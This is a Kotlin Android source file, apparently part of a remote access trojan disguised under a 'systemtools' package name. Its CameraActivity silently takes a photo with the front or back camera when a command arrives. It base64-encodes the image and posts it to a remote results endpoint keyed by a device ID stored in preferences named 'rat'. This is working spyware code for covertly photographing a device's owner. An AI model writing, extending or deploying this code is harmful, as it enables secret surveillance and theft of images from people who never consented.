package com.sohan.systemtools

import android.Manifest
import android.content.Context
import android.content.pm.PackageManager
import android.graphics.Bitmap
import android.graphics.BitmapFactory
import android.graphics.ImageFormat
import android.hardware.camera2.*
import android.media.ImageReader
import android.os.Bundle
import android.os.Handler
import android.os.HandlerThread
import android.util.Base64
import androidx.appcompat.app.AppCompatActivity
import androidx.core.app.ActivityCompat
import androidx.core.content.ContextCompat
import kotlinx.coroutines.*
import org.json.JSONObject
import java.io.ByteArrayOutputStream

class CameraActivity : AppCompatActivity() {
    private var front = false
    private var camera: CameraDevice? = null
    private var session: CameraCaptureSession? = null
    private var reader: ImageReader? = null
    private var thread: HandlerThread? = null
    private var resultSent = false

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        front = intent.getBooleanExtra("front", false)

        if (ContextCompat.checkSelfPermission(this, Manifest.permission.CAMERA) != PackageManager.PERMISSION_GRANTED) {
            ActivityCompat.requestPermissions(this, arrayOf(Manifest.permission.CAMERA), 100)
            return
        }
        doCapture()
    }

    override fun onRequestPermissionsResult(requestCode: Int, permissions: Array<out String>, grantResults: IntArray) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults)
        if (requestCode == 100) doCapture()
        else sendResult(null)
    }

    private fun doCapture() {
        try {
            val cm = getSystemService(Context.CAMERA_SERVICE) as CameraManager
            val targetFacing = if (front) CameraCharacteristics.LENS_FACING_FRONT else CameraCharacteristics.LENS_FACING_BACK
            val cameraId = cm.cameraIdList.firstOrNull {
                cm.getCameraCharacteristics(it).get(CameraCharacteristics.LENS_FACING) == targetFacing
            } ?: run { sendResult(null, "no front/back camera"); return }

            val chars = cm.getCameraCharacteristics(cameraId)
            val sizes = chars.get(CameraCharacteristics.SCALER_STREAM_CONFIGURATION_MAP)?.getOutputSizes(ImageFormat.JPEG)
            val size = sizes?.maxByOrNull { it.width * it.height } ?: run { sendResult(null, "no size"); return }

            reader = ImageReader.newInstance(size.width, size.height, ImageFormat.JPEG, 1)
            thread = HandlerThread("cam").also { it.start() }
            val handler = Handler(thread!!.looper)

            reader!!.setOnImageAvailableListener({ r ->
                val img = r.acquireLatestImage() ?: return@setOnImageAvailableListener
                val buf = img.planes[0].buffer
                val bytes = ByteArray(buf.remaining())
                buf.get(bytes)
                img.close()
                val bmp = BitmapFactory.decodeByteArray(bytes, 0, bytes.size)
                if (bmp != null) {
                    val maxDim = 1000
                    val scale = minOf(maxDim.toFloat() / bmp.width, maxDim.toFloat() / bmp.height, 1f)
                    val scaled = if (scale < 1f) Bitmap.createScaledBitmap(bmp, (bmp.width * scale).toInt(), (bmp.height * scale).toInt(), true) else bmp
                    val baos = ByteArrayOutputStream()
                    scaled.compress(Bitmap.CompressFormat.JPEG, 90, baos)
                    sendResult(Base64.encodeToString(baos.toByteArray(), Base64.NO_WRAP))
                } else sendResult(null, "decode failed")
            }, handler)

            // IMPORTANT: openCamera on MAIN thread (not handler)
            cm.openCamera(cameraId, object : CameraDevice.StateCallback() {
                override fun onOpened(cam: CameraDevice) {
                    camera = cam
                    try {
                        val req = cam.createCaptureRequest(CameraDevice.TEMPLATE_STILL_CAPTURE)
                        req.addTarget(reader!!.surface)
                        cam.createCaptureSession(listOf(reader!!.surface), object : CameraCaptureSession.StateCallback() {
                            override fun onConfigured(s: CameraCaptureSession) {
                                session = s
                                try {
                                    s.capture(req.build(), null, handler)
                                } catch (e: Exception) { sendResult(null, "capture: ${e.message}") }
                            }
                            override fun onConfigureFailed(s: CameraCaptureSession) {
                                sendResult(null, "session failed")
                            }
                        }, handler)
                    } catch (e: Exception) { sendResult(null, "req: ${e.message}") }
                }
                override fun onDisconnected(cam: CameraDevice) {}
                override fun onError(cam: CameraDevice, error: Int) {
                    sendResult(null, "camera error: $error")
                }
            }, null)  // ← main thread
        } catch (e: Exception) {
            sendResult(null, "ex: ${e.message}")
        }
    }

    private fun sendResult(b64: String?, errMsg: String? = null) {
        if (resultSent) return
        resultSent = true
        try { session?.close() } catch (_: Exception) {}
        try { camera?.close() } catch (_: Exception) {}
        try { reader?.close() } catch (_: Exception) {}
        try { thread?.quitSafely() } catch (_: Exception) {}

        val prefs = getSharedPreferences("rat", MODE_PRIVATE)
        val deviceId = prefs.getString("id", "unknown") ?: "unknown"
        CoroutineScope(Dispatchers.IO).launch {
            try {
                val payload = JSONObject().apply {
                    put("cmd", if (front) "camera_front" else "camera_back")
                    put("data", JSONObject().apply {
                        if (b64 != null) put("image", b64) else put("error", errMsg ?: "capture failed")
                    })
                    put("created", System.currentTimeMillis())
                }
                NetClient().post("/results/$deviceId.json", payload.toString())
            } catch (e: Exception) { e.printStackTrace() }
            withContext(Dispatchers.Main) { finish() }
        }
    }
}
